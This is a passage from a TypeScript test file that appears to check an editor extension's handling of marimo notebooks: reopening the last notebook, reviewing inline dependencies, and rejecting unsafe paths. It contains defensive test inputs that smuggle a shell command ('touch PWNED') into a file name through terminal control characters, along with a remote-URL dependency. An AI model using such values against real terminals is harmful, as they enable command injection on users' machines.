  await none.worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' })
  assert.equal(none.host.data().storage.lastNotebook, '/w/a.py')
  await none.worker.deactivate()

  const { host, worker, deps } = await mount({ storage: { lastNotebook: '/w/a.py' }, overrides: { sleep: never } })
  assert.equal(await worker.command('openLastNotebook'), 'Opened a.py')
  assert.equal(host.callsOf('terminal.create').length, 1)
  await deps.fs.remove('/w/a.py')
  assert.match(String(await worker.command('openLastNotebook')), /no longer exists/)
  assert.deepEqual(worker.refusals, [])
  await worker.deactivate()
})

test('openLastNotebook never skips the inline dependency review, and answers before a slow start ends', async () => {
  const risky = `# /// script\n# dependencies = ["x @ https://e.com/x.whl"]\n# ///\n${NB}`
  const review = await mount({ files: { '/w/a.py': risky }, storage: { lastNotebook: '/w/a.py' }, overrides: { sleep: never } })
  assert.match(String(await review.worker.command('openLastNotebook')), /was not opened/)
  assert.deepEqual(review.host.callsOf('terminal.create'), [])
  await review.worker.deactivate()

  const slow = await mount({
    lines: ['still installing'],
    storage: { lastNotebook: '/w/a.py' },
    overrides: { sleep: (ms) => (ms === 15_000 ? Promise.resolve() : never()) }
  })
  assert.match(String(await slow.worker.command('openLastNotebook')), /^Starting a\.py/)
  await slow.worker.deactivate()
})

test('a failed open is not remembered as the last notebook', async () => {
  const { host, worker } = await mount({ marimo: false })
  await assert.rejects(worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' }))
  assert.equal(host.data().storage.lastNotebook, undefined)
  await worker.deactivate()
})

// A terminal acts on these as keys, quotes or not: Ctrl-U clears the line, and what follows is a new command.
test('a notebook path with a control character is invalid_path: no terminal, no token, no record', async () => {
  const path = '/w/a\u0015touch PWNED\n.py'
  const { host, worker, deps } = await mount({ files: { [path]: NB } })
  await assert.rejects(worker.request('notebook.open', { path, workspaceId: 'w1' }), code('invalid_path'))
  assert.deepEqual(host.callsOf('terminal.create'), [])
  assert.equal(await deps.fs.exists(TOKEN_FILE), false)
  assert.equal(runtimes(host), undefined)
  await worker.deactivate()
})

test('an env path with a control character never reaches a terminal, and leaves no token file', async () => {
  const bad: EnvRecord = { id: 'existing:x', name: 'x', path: '/p\u0003/.venv', kind: 'existing', allowChanges: false }
  const { host, worker, deps } = await mount({
    storage: { envs: [bad], projectEnvs: { p1: 'existing:x' } },
    files: { [`${bad.path}/bin/marimo`]: '' }
  })
  await assert.rejects(worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' }), code('invalid_path'))
  assert.deepEqual(host.callsOf('terminal.create'), [])
  assert.equal(await deps.fs.exists(TOKEN_FILE), false)
  await worker.deactivate()
})

test('without an orca binary a workspace path with a control character opens no tab terminal', async () => {
  const { host, worker } = await mount({
    workspaces: [ws({ path: '/w\u0015x' })],
    files: { '/w\u0015x/.keep': '' },
    overrides: { orcaBin: async () => null }
  })
  await assert.rejects(worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' }), code('invalid_path'))
  assert.equal(host.callsOf('terminal.create').length, 1, 'only marimo itself was started')
  await worker.deactivate()
})

test('a sandbox start ignores uv config files, so a workspace uv.toml cannot choose the package index', async () => {
  const { host, worker } = await mount({ files: { '/w/a.py': INLINE } })
  await worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' })
  const [call] = host.callsOf('terminal.create') as { command: string }[]
  assert.ok(call.command.startsWith(`'/usr/bin/env' 'UV_NO_CONFIG=1' '${DEFAULT_MARIMO}' 'edit'`), call.command)
  await worker.deactivate()
})
